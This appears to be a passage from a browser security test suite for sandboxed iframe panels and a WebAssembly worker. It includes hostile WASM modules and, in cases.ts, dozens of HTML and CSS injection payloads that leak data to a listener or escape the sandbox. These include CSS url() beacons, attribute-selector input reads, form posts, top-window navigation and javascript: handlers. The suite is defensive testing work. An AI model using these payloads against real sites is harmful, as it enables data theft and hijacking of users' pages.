  const fill = (root, data, doSelf) => {
    for (const el of Q.call(root, "[data-each]")) {
      const k = A.call(el, "data-each"); if (!H(data, k) || !Array.isArray(data[k])) continue;
      if (!tpl.has(el)) { const t = first.call(el); if (!t) continue; tpl.set(el, clone.call(t, true)); }
      text.call(el, ""); const rows = data[k], n = Math.min(rows.length, MAX);
      for (let i = 0; i < n; i++) { const row = clone.call(tpl.get(el), true); if (rows[i] && typeof rows[i] === "object") fill(row, rows[i]); append.call(el, row); }
      if (rows.length > MAX) S.call(el, "data-clipped", String(rows.length)); else R.call(el, "data-clipped");
    }
    for (const el of Q.call(root, "[data-bind]")) { const k = A.call(el, "data-bind"); if (H(data, k) && prim(data[k])) text.call(el, String(data[k])); }
    for (const el of Q.call(root, "[data-state]")) { if (!stateKey.has(el)) stateKey.set(el, A.call(el, "data-state")); const k = stateKey.get(el); if (H(data, k) && prim(data[k])) S.call(el, "data-state", String(data[k])); }
    for (const el of Q.call(root, "[data-if]")) { const k = A.call(el, "data-if"); if (H(data, k)) { if (data[k] === true) R.call(el, "hidden"); else S.call(el, "hidden", ""); } }
  };
  const asks = (t) => { const o = {}; for (const a of t.attributes) if (a.name.startsWith("data-") && a.name !== "data-ask") o[a.name.slice(5)] = a.value; return o; };
  on.call(doc, "click", (e) => {
    if (!port || !e.isTrusted || !(e.target instanceof Element)) return;
    const t = C.call(e.target, "[data-on-click],[data-ask]"); if (!t) return;
    const name = A.call(t, "data-on-click"), ask = A.call(t, "data-ask");
    if (ask !== null) port.postMessage({ type: "ask", ask, values: asks(t), trusted: true });
    else port.postMessage({ type: "event", name, trusted: true });
  }, true);
  on.call(doc, "input", (e) => {
    if (!port || !e.isTrusted || !(e.target instanceof Element)) return;
    const t = e.target, name = A.call(t, "data-on-input"); if (name === null) return;
    const value = t instanceof IN ? inVal.call(t) : t instanceof TA ? taVal.call(t) : null;
    port.postMessage({ type: "event", name, value, trusted: true });
  }, true);
  on.call(window, "message", (e) => {
    if (port || e.source !== P || !e.ports[0]) return;
    port = e.ports[0];
    port.onmessage = (m) => {
      const d = m.data; if (!d || typeof d !== "object") return;
      if (d.type === "data" && d.values && typeof d.values === "object") fill(doc.documentElement, d.values);
      /*TEST-ONLY*/ if (d.type === "peek") { const out = []; for (const el of DQ.call(doc, d.sel)) out.push(readText.call(el)); port.postMessage({ type: "peeked", out }); }
    };
    port.postMessage({ type: "ready" });
  });
})();
```

### web/worker.js: the logic Worker

```js
const ALLOWED = (i) => i.module === "agx" && i.name === "send" && i.kind === "function";
let inst, mem, MAXMSG = 256 * 1024, dec = new TextDecoder("utf-8", { fatal: true }), enc = new TextEncoder(), checkImports = true;
onmessage = async ({ data }) => {
  try {
    if (data.load) {
      MAXMSG = data.maxMsg ?? MAXMSG; checkImports = data.checkImports !== false;
      const mod = await WebAssembly.compile(data.load);
      if (checkImports) for (const i of WebAssembly.Module.imports(mod)) if (!ALLOWED(i)) { postMessage({ refused: `import ${i.module}.${i.name}` }); return; }
      const send = (p, l) => {
        p >>>= 0; l >>>= 0;
        if (l > MAXMSG) { postMessage({ refused: `message of ${l} bytes` }); return; }
        const buf = mem.buffer; if (p + l > buf.byteLength) { postMessage({ refused: "out of bounds" }); return; }
        let m; try { m = JSON.parse(dec.decode(new Uint8Array(buf, p, l))); } catch { postMessage({ refused: "not JSON" }); return; }
        postMessage({ out: m });
      };
      const imports = { agx: { send } }; if (data.extraImports) imports.env = { fetch: () => { postMessage({ out: { type: "imported-call-ran" } }); return 0; } };
      inst = await WebAssembly.instantiate(mod, imports); mem = inst.exports.memory;
      postMessage({ loaded: true, mem: mem.buffer.byteLength });
    } else if (data.msg !== undefined) {
      const b = enc.encode(JSON.stringify(data.msg)), p = inst.exports.alloc(b.length) >>> 0;
      if (p + b.length > mem.buffer.byteLength) { postMessage({ refused: "alloc out of bounds" }); postMessage({ done: data.id }); return; }
      new Uint8Array(mem.buffer, p, b.length).set(b); inst.exports.receive(p, b.length);
      postMessage({ done: data.id, mem: mem.buffer.byteLength });
    }
  } catch (e) { postMessage({ trap: String(e && e.message || e) }); }
};
```

### web/app.js: the test app, gate and logic runtime

```js
const q = new URLSearchParams(location.search); const RUN = q.get("run") || "";
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const b64 = (s) => Uint8Array.from(atob(s), (c) => c.charCodeAt(0));
const state = window.state = { ran: [], loads: 0, msgs: [], frames: [], appClicks: 0, keys: "" };
addEventListener("message", (e) => { if (e.data && e.data.ran) state.ran.push(e.data.ran); if (e.data && e.data.read) state.ran.push("read:" + e.data.read); });
let HARD, NAIVE, HH, HN;
const POLICY = (o, rm) => {
  const has = (k) => !rm.includes(k), parts = [];
  if (has("default")) parts.push("default-src 'none'");
  parts.push(has("style") ? "style-src 'unsafe-inline'" : "style-src * 'unsafe-inline'");
  if (has("base")) parts.push("base-uri 'none'"); if (has("form")) parts.push("form-action 'none'");
  parts.push(has("script") ? `script-src '${o.hash}'` : "script-src * 'unsafe-inline' 'unsafe-eval'");
  return parts.join("; ");
};
const SB = (rm) => { const s = ["allow-scripts"]; if (rm.includes("sb-forms")) s.push("allow-forms"); if (rm.includes("sb-popups")) s.push("allow-popups"); if (rm.includes("sb-top")) s.push("allow-top-navigation"); if (rm.includes("sb-origin")) s.push("allow-same-origin"); if (rm.includes("sb-downloads")) s.push("allow-downloads"); if (rm.includes("sb-modals")) s.push("allow-modals"); return s.join(" "); };
window.mount = async ({ src, html, rm = [], naive = false, plain = false, noPort = false, x = 0, y = 0, w = 600, h = 400, slot = "slot" }) => {
  const shim = naive ? NAIVE : HARD, hash = naive ? HN : HH;
  const f = document.createElement("iframe"); if (!plain) f.setAttribute("sandbox", SB(rm));
  f.style.cssText = `position:absolute;left:${x}px;top:${y}px;width:${w}px;height:${h}px;border:0`;
  const head = plain ? "" : `<meta http-equiv="Content-Security-Policy" content="${POLICY({ hash }, rm).replaceAll('"', "&quot;")}">`;
  if (src) f.src = src; else f.srcdoc = `<!doctype html><meta charset=utf-8>${head}<script>${shim}<\/script>${html}`;
  const rec = { f, loads: 0, msgs: [], port: null };
  const first = new Promise((r) => (f.onload = () => { rec.loads++; state.loads++; r(); }));
  document.body.append(f); await Promise.race([first, wait(1500)]);
  const ch = new MessageChannel(); rec.port = ch.port1; ch.port1.onmessage = (m) => { rec.msgs.push(m.data); state.msgs.push(m.data); };
  if (!noPort) try { f.contentWindow.postMessage("port", "*", [ch.port2]); } catch {}
  rec.ch = ch; state.frames.push(rec); return rec;
};
window.results = () => ({ ran: state.ran, loads: state.loads, msgs: state.msgs, appClicks: state.appClicks, href: location.href, focus: document.hasFocus(), keys: state.keys, approvals: state.approvals || 0 });
window.send = (m, i = 0) => state.frames[i].port.postMessage(m);
window.peek = async (sel, i = 0) => { const r = state.frames[i]; const n = r.msgs.length; r.port.postMessage({ type: "peek", sel }); for (let k = 0; k < 40; k++) { await wait(25); const got = r.msgs.slice(n).find((m) => m.type === "peeked"); if (got) return got.out; } return null; };

/* App-side gate: what the app does with an ask from a panel. */
window.gate = ({ armMs = 500, inert = true, oneOpen = true, requireTrusted = true, rate = 60 } = {}) => {
  state.approvals = 0; state.opened = 0; state.refused = 0; let open = null, stamps = [];
  const frame = state.frames[0];
  frame.port.onmessage = (m) => {
    const d = m.data; state.msgs.push(d); if (d.type !== "ask") return;
    const now = performance.now(); stamps = stamps.filter((t) => now - t < 1000);
    if (stamps.length >= rate || (oneOpen && open) || (requireTrusted && d.trusted !== true)) { state.refused++; return; }
    stamps.push(now); state.opened++;
    const o = document.createElement("div"); o.id = "approval";
    o.style.cssText = "position:absolute;left:150px;top:100px;width:300px;height:200px;background:#eee;z-index:9";
    const b = document.createElement("button"); b.textContent = "Approve"; b.style.cssText = "width:100%;height:100%"; o.append(b); document.body.append(o);
    if (inert) frame.f.inert = true; const armed = performance.now() + armMs;
    b.addEventListener("click", (e) => { if (!e.isTrusted || performance.now() < armed) return; state.approvals++; o.remove(); frame.f.inert = false; open = null; });
    open = o;
  };
};
window.closeApproval = () => { const o = document.getElementById("approval"); if (o) o.remove(); state.frames[0].f.inert = false; };

/* The app's logic runtime. */
class Logic {
  constructor(opts = {}) { this.o = { timeMs: 50, kill: true, coalesce: true, closed: true, askRate: 60, crashLimit: 3, ...opts }; this.crashes = 0; this.unwell = false; this.log = []; this.applied = 0; this.asks = 0; this.refusedAsks = 0; this.latest = null; this.stamps = []; this.gesture = false; this.mem = 0; }
  async start(bytes, extra = {}) {
    this.bytes = bytes; this.extra = extra; this.w = new Worker("/worker.js");
    return new Promise((res) => {
      const t = this.o.kill ? setTimeout(() => { this.fail("load timeout"); res("timeout"); }, Math.max(this.o.timeMs, 250)) : null;
      this.w.onmessage = ({ data: d }) => {
        if (d.loaded) { clearTimeout(t); this.mem = d.mem; res("loaded"); return; }
        if (d.refused && !this.loadedOnce && /^import/.test(d.refused)) { clearTimeout(t); this.log.push("refused:" + d.refused); res("refused"); return; }
        if (d.trap && !this.inflight) { clearTimeout(t); this.fail("trap:" + d.trap); res("trap"); return; }
        this.on(d);
      };
      this.w.onerror = () => this.fail("worker error");
      this.w.postMessage({ load: bytes, ...extra });
    });
  }
  fail(why) { this.log.push(why); if (this.w) this.w.terminate(); this.w = null; this.crashes++; if (this.crashes >= this.o.crashLimit) this.unwell = true; if (this.resolve) { this.resolve(why); this.resolve = null; } }
  on(d) {
    if (d.done !== undefined) { clearTimeout(this.timer); this.mem = d.mem ?? this.mem; if (this.resolve) { this.resolve("done"); this.resolve = null; } return; }
    if (d.trap) { clearTimeout(this.timer); this.fail("trap:" + d.trap); return; }
    if (d.refused) { this.log.push("refused:" + d.refused); return; }
    const m = d.out;
    if (this.o.closed && (!m || typeof m !== "object" || !["set_data", "read", "subscribe", "ask"].includes(m.type))) { this.log.push("refused:type"); return; }
    if (this.o.closed && (m.type === "read" || m.type === "subscribe") && Object.keys(m).some((k) => !["type", "resource"].includes(k))) { this.log.push("refused:id"); return; }
    if (m.type === "set_data") { if (this.o.coalesce) { this.latest = m.values; if (!this.raf) this.raf = requestAnimationFrame(() => { this.raf = 0; this.applied++; }); } else { this.applied++; this.latest = m.values; } }
    else if (m.type === "ask") {
      const now = performance.now(); this.stamps = this.stamps.filter((t) => now - t < 1000);
      if (this.stamps.length >= this.o.askRate) { this.refusedAsks++; return; }
      this.stamps.push(now); this.asks++;
    } else this.log.push("out:" + m.type + ":" + JSON.stringify(m));
  }
  send(msg) {
    return new Promise((res) => {
      if (!this.w) return res("dead"); this.resolve = res; this.inflight = true;
      if (this.o.kill) this.timer = setTimeout(() => this.fail("time limit"), this.o.timeMs);
      this.w.postMessage({ msg, id: 1 });
    });
  }
}
window.logicTest = async (name, bytesB64, opts = {}, script = []) => {
  const l = new Logic(opts); window.lastLogic = l; const t0 = performance.now();
  const startResult = await l.start(b64(bytesB64), opts.extra || {});
  const out = { start: startResult, sends: [] };
  if (startResult === "loaded") for (const m of script.length ? script : [{ type: "event", name: "x" }]) out.sends.push(await Promise.race([l.send(m), wait(opts.waitMs ?? 700).then(() => "no reply")]));
  await wait(60);
  Object.assign(out, { log: l.log, applied: l.applied, asks: l.asks, refusedAsks: l.refusedAsks, unwell: l.unwell, crashes: l.crashes, mem: l.mem, ms: Math.round(performance.now() - t0), latest: l.latest && JSON.stringify(l.latest).slice(0, 80) });
  if (l.w) l.w.terminate(); return out;
};
window.crashLoop = async (bytesB64) => { const l = new Logic(); let n = 0; for (let i = 0; i < 10 && !l.unwell; i++) { n++; const r = await l.start(b64(bytesB64)); if (r === "loaded") await Promise.race([l.send({ type: "event", name: "x" }), wait(300)]); } return { attempts: n, unwell: l.unwell, crashes: l.crashes }; };

/* The freeze meter. */
window.freeze = async (html, { naive = false, settle = 2000, rm = [] } = {}) => {
  let worst = 0, last = performance.now(), going = true; const tick = () => { const n = performance.now(); worst = Math.max(worst, n - last); last = n; if (going) setTimeout(tick, 4); }; tick();
  const t0 = performance.now(); const r = await mount({ html, naive, rm }); const loadMs = performance.now() - t0; await wait(settle); going = false; const res = { loadMs: Math.round(loadMs), worstMs: Math.round(worst) }; r.f.remove(); state.frames.pop(); return res;
};
(async () => {
  [HARD, NAIVE] = await Promise.all(["/hard.js", "/naive.js"].map((u) => fetch(u).then((r) => r.text())));
  [HH, HN] = await Promise.all(["hard.js", "naive.js"].map((f) => fetch("/hash?f=" + f).then((r) => r.text())));
  const b = document.createElement("button"); b.id = "appbtn"; b.textContent = "app"; b.style.cssText = "position:absolute;left:700px;top:20px;width:150px;height:60px;z-index:1"; b.onclick = (e) => { if (e.isTrusted) state.appClicks++; }; document.body.append(b);
  const i = document.createElement("input"); i.id = "appinput"; i.style.cssText = "position:absolute;left:700px;top:100px;width:150px;height:30px"; i.oninput = () => { state.keys = i.value; }; document.body.append(i);
  window.ready = true;
})();
```

### wasm.ts: hostile modules, no toolchain

```ts
// A tiny WebAssembly assembler, so hostile modules need no toolchain.
const leb = (v: number): number[] => { const o = []; do { let b = v & 127; v >>>= 7; if (v) b |= 128; o.push(b); } while (v); return o; };
const sleb = (v: number): number[] => { const o = []; for (;;) { const b = v & 127; v >>= 7; if ((v === 0 && !(b & 64)) || (v === -1 && b & 64)) { o.push(b); return o; } o.push(b | 128); } };
const str = (s: string) => { const b = [...new TextEncoder().encode(s)]; return [...leb(b.length), ...b]; };
const vec = (items: number[][]) => [...leb(items.length), ...items.flat()];
const sec = (id: number, body: number[]) => [id, ...leb(body.length), ...body];
export const I = { c: (v: number) => [0x41, ...sleb(v)], send: [0x10, 0], };
export type Mod = { data?: [number, string][]; receive?: number[]; locals?: number; memMin?: number; memMax?: number | null; extraImport?: boolean; start?: number[]; pad?: number; dropSend?: boolean };
export function build(m: Mod): Uint8Array {
  const types = [[0x60, 2, 0x7f, 0x7f, 0], [0x60, 1, 0x7f, 1, 0x7f], [0x60, 0, 0], [0x60, 0, 1, 0x7f]];
  const imports = [[...str("agx"), ...str("send"), 0, 0]]; if (m.extraImport) imports.push([...str("env"), ...str("fetch"), 0, 3]);
  const n = imports.length; const fns = [1, 0]; if (m.start) fns.push(2);
  const memMin = m.memMin ?? 2, memMax = m.memMax === undefined ? 16 : m.memMax;
  const mem = memMax === null ? [0, ...leb(memMin)] : [1, ...leb(memMin), ...leb(memMax)];
  const body = (locals: number, code: number[]) => { const inner = [...(locals ? [1, ...leb(locals), 0x7f] : [0]), ...code, 0x0b]; return [...leb(inner.length), ...inner]; };
  const codes = [body(0, [...I.c(2048)]), body(m.locals ?? 0, m.receive ?? [])]; if (m.start) codes.push(body(0, m.start));
  const out = [0, 0x61, 0x73, 0x6d, 1, 0, 0, 0, ...sec(1, vec(types)), ...sec(2, vec(imports)), ...sec(3, vec(fns.map((f) => [f]))), ...sec(5, [1, ...mem]),
    ...sec(7, vec([[...str("memory"), 2, 0], [...str("alloc"), 0, ...leb(n)], [...str("receive"), 0, ...leb(n + 1)]])), ...(m.start ? sec(8, leb(n + 2)) : []), ...sec(10, vec(codes)),
    ...(m.data?.length ? sec(11, vec(m.data.map(([o, s]) => [0, ...I.c(o), 0x0b, ...str(s)]))) : [])];
  if (m.pad) { const name = str("pad"); const payload = new Array(m.pad).fill(0); out.push(0, ...leb(name.length + payload.length), ...name); const u = new Uint8Array(out.length + m.pad); u.set(out); return u; }
  return new Uint8Array(out);
}
const J = (o: any) => JSON.stringify(o);
export const send = (off: number, s: string) => [...I.c(off), ...I.c(s.length), ...I.send];
const flood = (off: number, len: number, count: number) => [0x03, 0x40, ...I.c(off), ...I.c(len), ...I.send, 0x20, 2, ...I.c(1), 0x6a, 0x22, 2, ...I.c(count), 0x48, 0x0d, 0, 0x0b];
const SET = J({ type: "set_data", values: { total: "1" } }), ASK = J({ type: "ask", ask: "trade" });
export const MODS: Record<string, Uint8Array> = {
  good: build({ data: [[1024, SET]], receive: send(1024, SET) }),
  badImport: build({ extraImport: true, data: [[1024, SET]], receive: [...I.c(0x41), 0x1a, ...send(1024, SET)].slice(3) && [0x10, 1, 0x1a, ...send(1024, SET)] }),
  loop: build({ receive: [0x03, 0x40, 0x0c, 0, 0x0b] }),
  startLoop: build({ receive: [], start: [0x03, 0x40, 0x0c, 0, 0x0b] }),
  noMax: build({ memMax: null, data: [[1024, J({ type: "set_data", values: { grow: "ok" } })], [1200, J({ type: "set_data", values: { grow: "fail" } })]], receive: [...I.c(1536), 0x40, 0, ...I.c(-1), 0x46, 0x04, 0x40, ...send(1200, J({ type: "set_data", values: { grow: "fail" } })), 0x05, ...send(1024, J({ type: "set_data", values: { grow: "ok" } })), 0x0b] }),
  capped: build({ memMax: 512, data: [[1024, J({ type: "set_data", values: { grow: "ok" } })], [1200, J({ type: "set_data", values: { grow: "fail" } })]], receive: [...I.c(1536), 0x40, 0, ...I.c(-1), 0x46, 0x04, 0x40, ...send(1200, J({ type: "set_data", values: { grow: "fail" } })), 0x05, ...send(1024, J({ type: "set_data", values: { grow: "ok" } })), 0x0b] }),
  overMax: build({ memMax: 1024, receive: [] }),
  huge: build({ receive: [], pad: 2 * 1024 * 1024 + 10 }),
  floodData: build({ locals: 1, data: [[1024, SET]], receive: flood(1024, SET.length, 20000) }),
  floodAsk: build({ locals: 1, data: [[1024, ASK]], receive: flood(1024, ASK.length, 10000) }),
  bigMsg: build({ memMin: 16, receive: [...I.c(0), ...I.c(400 * 1024), ...I.send] }),
  garbage: build({ data: [[1024, "\u0001not json"]], receive: [...I.c(1024), ...I.c(9), ...I.send] }),
  oob: build({ receive: [...I.c(0x7fffff00), ...I.c(1000), ...I.send] }),
  badType: build({ data: [[1024, J({ type: "fetch", url: "http://evil" })]], receive: send(1024, J({ type: "fetch", url: "http://evil" })) }),
  otherOrb: build({ data: [[1024, J({ type: "read", resource: "book", orb: "someone-else" })]], receive: send(1024, J({ type: "read", resource: "book", orb: "someone-else" })) }),
  crash: build({ receive: [0x00] }),
};
```

### cases.ts: the attacks

```ts
export type Ctx = { L: (t?: string) => string; E: (t?: string) => string; J: (t?: string) => string; dns: string; tcp: string };
export type Case = { id: string; row: string; html: (c: Ctx) => string; click?: boolean; d: string[]; ev?: "dns" | "tcp"; note?: string };
const GO = `<style>.go{position:absolute;left:0;top:0;width:100%;height:100%;display:block}</style>`;
const css = (rule: (c: Ctx) => string) => (c: Ctx) => `<style>${rule(c)}</style><div class="x">x</div><input class="x" value="abc">`;
const R1 = "CSS: url() in any property", R2 = "CSS: reading typed input", R3 = "CSS: remote font / unicode-range", R4 = "CSS: @import", R5 = "CSS: link stylesheet, prefetch, preload", R6 = "CSS: dns-prefetch, preconnect", R7 = "CSS: img, video, audio, object, embed, svg image";
const F1 = "Frame: meta refresh", F2 = "Frame: link click", F3 = "Frame: form", F4 = "Frame: target=_blank", F5 = "Frame: a ping", F6 = "Frame: nested frame", F7 = "Frame: base", F8 = "Frame: second policy", F9 = "Frame: top window, app's page";
const C1 = "Code: script tag", C2 = "Code: event handlers", C3 = "Code: javascript: URLs";
const dd = ["default"];
const url = (id: string, rule: string, row = R1): Case => ({ id, row, d: dd, html: css((c) => rule.replaceAll("@L", c.L())) });
export const CASES: Case[] = [
  url("css-background", ".x{background:url(@L)}"), url("css-background-image", ".x{background-image:url(@L)}"), url("css-border-image", ".x{border:5px solid;border-image:url(@L) 1}"), url("css-mask", ".x{mask-image:url(@L)}"), url("css-cursor", ".x{cursor:url(@L),auto}"), url("css-list-style", "div{display:list-item;list-style-image:url(@L)}"), url("css-content", ".x::before{content:url(@L)}"), url("css-filter", ".x{filter:url(@L#f)}"), url("css-image-set", ".x{background-image:image-set(url(@L) 1x)}"), url("css-webkit-image-set", ".x{background-image:-webkit-image-set(url(@L) 1x)}"), url("css-escape-url", ".x{background:\\75\\72\\6c(@L)}"), url("css-comment-url", ".x{background:u/**/rl(@L)}"), url("css-var-url", ".x{--a:url(@L);background:var(--a)}"), url("css-shape-outside", ".x{float:left;shape-outside:url(@L)}"), url("css-clip-path", ".x{clip-path:url(@L#c)}"),
  { id: "style-attr-url", row: R1, d: dd, html: (c) => `<div style="background:url(${c.L()})">x</div>` },
  { id: "body-background-attr", row: R1, d: dd, html: (c) => `<table background="${c.L()}"><tr><td>x</td></tr></table>` },
  url("css-attr-selector", "input[value^=a]{background:url(@L)}", R2),
  { id: "font-face", row: R3, d: dd, html: css((c) => `@font-face{font-family:f;src:url(${c.L()})} .x{font-family:f}`) },
  { id: "unicode-range", row: R3, d: dd, html: (c) => `<style>@font-face{font-family:f;src:url(${c.L()});unicode-range:U+78} div{font-family:f}</style><div>x</div>` },
  { id: "css-import", row: R4, d: ["style"], html: css((c) => `@import url(${c.L()});`) },
  { id: "link-stylesheet", row: R5, d: ["style"], html: (c) => `<link rel="stylesheet" href="${c.L()}">` },
  { id: "link-prefetch", row: R5, d: dd, html: (c) => `<link rel="prefetch" href="${c.L()}">` },
  { id: "link-preload", row: R5, d: dd, html: (c) => `<link rel="preload" as="image" href="${c.L()}">` },
  { id: "link-icon", row: R5, d: dd, html: (c) => `<link rel="icon" href="${c.L()}">` },
  { id: "link-modulepreload", row: R5, d: ["script"], html: (c) => `<link rel="modulepreload" href="${c.L()}">` },
  { id: "dns-prefetch", row: R6, d: ["plain"], ev: "dns", html: (c) => `<link rel="dns-prefetch" href="http://${c.dns}/">` },
  { id: "dns-prefetch-off", row: R6, d: ["plain"], ev: "dns", html: (c) => `<meta http-equiv="x-dns-prefetch-control" content="off"><link rel="dns-prefetch" href="http://${c.dns}/">` },
  { id: "preconnect", row: R6, d: ["plain"], ev: "tcp", html: (c) => `<link rel="preconnect" href="${c.tcp}">` },
  ...[["img", (c: Ctx) => `<img src="${c.L()}">`], ["img-srcset", (c: Ctx) => `<img srcset="${c.L()} 1x">`], ["picture", (c: Ctx) => `<picture><source srcset="${c.L()}"><img></picture>`], ["input-image", (c: Ctx) => `<input type="image" src="${c.L()}">`], ["video-poster", (c: Ctx) => `<video poster="${c.L()}"></video>`], ["video-src", (c: Ctx) => `<video src="${c.L()}"></video>`], ["audio", (c: Ctx) => `<audio autoplay src="${c.L()}"></audio>`], ["track", (c: Ctx) => `<video><track default src="${c.L()}"></video>`], ["object", (c: Ctx) => `<object data="${c.L()}"></object>`], ["embed", (c: Ctx) => `<embed src="${c.L()}">`], ["svg-image", (c: Ctx) => `<svg><image href="${c.L()}"/></svg>`], ["svg-use", (c: Ctx) => `<svg><use href="${c.L()}#a"/></svg>`], ["svg-feimage", (c: Ctx) => `<svg><filter id="f"><feImage href="${c.L()}"/></filter><rect filter="url(#f)" width="9" height="9"/></svg>`]].map(([id, html]) => ({ id: id as string, row: R7, d: id === "object" || id === "embed" ? ["default", "frame-src"] : dd, html: html as any })),
  { id: "meta-refresh", row: F1, d: ["frame-src"], html: (c) => `<meta http-equiv="refresh" content="0;url=${c.E()}">` },
  { id: "meta-refresh-data", row: F1, d: ["frame-src", "script"], html: (c) => `<meta http-equiv="refresh" content="0;url=data:text/html,<script>parent.postMessage({ran:'data-page'},'*')</script>">` },
  { id: "meta-refresh-js", row: F1, d: ["frame-src", "script"], html: (c) => `<meta http-equiv="refresh" content="0;url=javascript:${c.J()}">` },
  { id: "link-click", row: F2, click: true, d: ["frame-src"], html: (c) => `${GO}<a class="go" href="${c.E()}">x</a>` },
  { id: "svg-link-click", row: F2, click: true, d: ["frame-src"], html: (c) => `${GO}<svg class="go"><a href="${c.E()}"><rect width="100%" height="100%"/></a></svg>` },
  { id: "area-click", row: F2, click: true, d: ["frame-src"], html: (c) => `<img usemap="#m" style="position:absolute;left:0;top:0;width:100%;height:100%" src="data:image/gif;base64,R0lGODlhAQABAAAAACw="><map name="m"><area shape="default" href="${c.E()}"></map>`, note: "the area needs the image to load, which the policy also blocks" },
  { id: "download-link", row: F2, click: true, d: ["sb-downloads", "frame-src"], html: (c) => `${GO}<a class="go" download href="${c.L()}">x</a>` },
  { id: "form-get", row: F3, click: true, d: ["sb-forms", "form", "frame-src"], html: (c) => `${GO}<form action="${c.E()}"><button class="go">x</button></form>` },
  { id: "form-post", row: F3, click: true, d: ["sb-forms", "form", "frame-src"], html: (c) => `${GO}<form method="post" action="${c.E()}"><input name="secret" value="1"><button class="go">x</button></form>` },
  { id: "button-formaction", row: F3, click: true, d: ["sb-forms", "form", "frame-src"], html: (c) => `${GO}<form><button class="go" formaction="${c.E()}">x</button></form>` },
  { id: "target-blank", row: F4, click: true, d: ["sb-popups"], html: (c) => `${GO}<a class="go" target="_blank" href="${c.E()}">x</a>` },
  { id: "form-target-blank", row: F4, click: true, d: ["sb-popups", "sb-forms", "form", "frame-src"], html: (c) => `${GO}<form method="post" target="_blank" action="${c.E()}"><button class="go">x</button></form>` },
  { id: "a-ping", row: F5, click: true, d: dd, html: (c) => `${GO}<a class="go" href="#" ping="${c.L()}">x</a>` },
  { id: "nested-remote", row: F6, d: ["default", "frame-src"], html: (c) => `<iframe src="${c.E()}"></iframe>` },
  { id: "nested-srcdoc", row: F6, d: ["default", "script", "frame-src"], html: (c) => `<iframe srcdoc="<script>${c.J().replaceAll('"', "&quot;")}</script>"></iframe>` },
  { id: "base-link", row: F7, click: true, d: ["base", "frame-src"], html: (c) => `${GO}<base href="${c.E().replace(/\/escape.*/, "/escape/")}"><a class="go" href="x${c.E().match(/\?.*/)![0]}">x</a>` },
  { id: "base-img", row: F7, d: ["base", "default"], html: (c) => `<base href="${c.L().replace(/\/leak.*/, "/")}"><img src="leak${c.L().match(/\?.*/)![0]}">` },
  { id: "meta-csp-loosen", row: F8, d: ["script"], html: (c) => `<meta http-equiv="Content-Security-Policy" content="default-src *; script-src * 'unsafe-inline'"><script>${c.J()}</script>` },
  { id: "top-link", row: F9, click: true, d: ["sb-top"], html: (c) => `${GO}<a class="go" target="_top" href="${c.E()}">x</a>` },
  { id: "top-form", row: F9, click: true, d: ["sb-top", "sb-forms", "form"], html: (c) => `${GO}<form method="post" target="_top" action="${c.E()}"><button class="go">x</button></form>` },
  { id: "top-script", row: F9, d: ["sb-top", "script"], html: (c) => `<script>top.location="${c.E()}"</script>` },
  { id: "read-parent", row: F9, d: ["sb-origin", "script"], html: () => `<script>try{parent.postMessage({read:parent.document.title||"read-ok"},"*")}catch(e){}</script>` },
  { id: "script", row: C1, d: ["script"], html: (c) => `<script>${c.J()}</script>` },
  { id: "svg-script", row: C1, d: ["script"], html: (c) => `<svg><script>${c.J()}</script></svg>` },
  { id: "module-script", row: C1, d: ["script"], html: (c) => `<script type="module">${c.J()}</script>` },
  { id: "remote-script", row: C1, d: ["script"], html: (c) => `<script src="${c.L("js")}"></script>` },
  { id: "onclick", row: C2, click: true, d: ["script"], html: (c) => `${GO}<button class="go" onclick="${c.J().replaceAll('"', "&quot;")}">x</button>` },
  { id: "onerror", row: C2, d: ["script"], html: (c) => `<img src="x" onerror="${c.J().replaceAll('"', "&quot;")}">` },
  { id: "svg-onload", row: C2, d: ["script"], html: (c) => `<svg onload="${c.J().replaceAll('"', "&quot;")}"></svg>` },
  { id: "animate-onbegin", row: C2, d: ["script"], html: (c) => `<svg><animate attributeName="x" dur="1s" onbegin="${c.J().replaceAll('"', "&quot;")}"/></svg>` },
  { id: "details-ontoggle", row: C2, d: ["script"], html: (c) => `<details open ontoggle="${c.J().replaceAll('"', "&quot;")}">x</details>` },
  { id: "autofocus-onfocus", row: C2, d: ["script", "sb-origin"], html: (c) => `<input autofocus onfocus="${c.J().replaceAll('"', "&quot;")}">` },
  { id: "foreignobject", row: C2, d: ["script"], html: (c) => `<svg><foreignObject><img src="x" onerror="${c.J().replaceAll('"', "&quot;")}"></foreignObject></svg>` },
  { id: "js-link", row: C3, click: true, d: ["script", "frame-src"], html: (c) => `${GO}<a class="go" href="javascript:${c.J().replaceAll('"', "&quot;")}">x</a>` },
  { id: "js-iframe", row: C3, d: ["script", "default", "frame-src"], html: (c) => `<iframe src="javascript:${c.J().replaceAll('"', "&quot;")}"></iframe>` },
  { id: "js-object", row: C3, d: ["script", "default", "frame-src"], html: (c) => `<object data="javascript:${c.J().replaceAll('"', "&quot;")}"></object>` },
];
// Panels the check must accept, with no network, working on every browser.
export const GOOD = {
  book: `<style>.row{display:flex;gap:8px;color:var(--agx-text)} [data-state="up"]{color:rgb(0,128,0)} [data-state="down"]{color:rgb(200,0,0)} button:hover{background:#eee}</style><section><h2><span data-bind="symbol">-</span></h2><p class="row" data-state="side"><strong data-bind="total">-</strong></p><ul data-each="bids"><li><span data-bind="px">-</span></li></ul><p data-if="stale">stale</p><button class="buy" data-on-click="buy">Buy</button><input class="size" type="number" data-on-input="size" value="1"></section>`,
};
```

### fuzz.ts: re-parse stability

```ts
// Re-parse stability. Random markup through the check; every accepted result must be a fixed point, allow-list only.
import { checkPanel, parseBody, treeOf } from "./check";
const bits = ["<div>","</div>","<span>","</span>","<p>","</p>","<pre>","</pre>","<code>","<ul>","<li>","</li>","</ul>","<ol>","<details>","</details>","<summary>","</summary>","<button>","</button>","<label>","</label>","<textarea>","</textarea>","<input>","<input type=text>","<br>","<hr>","<h1>","</h1>","<strong>","</strong>","<em>","</em>","<small>","<section>","</section>","<header>","<footer>",
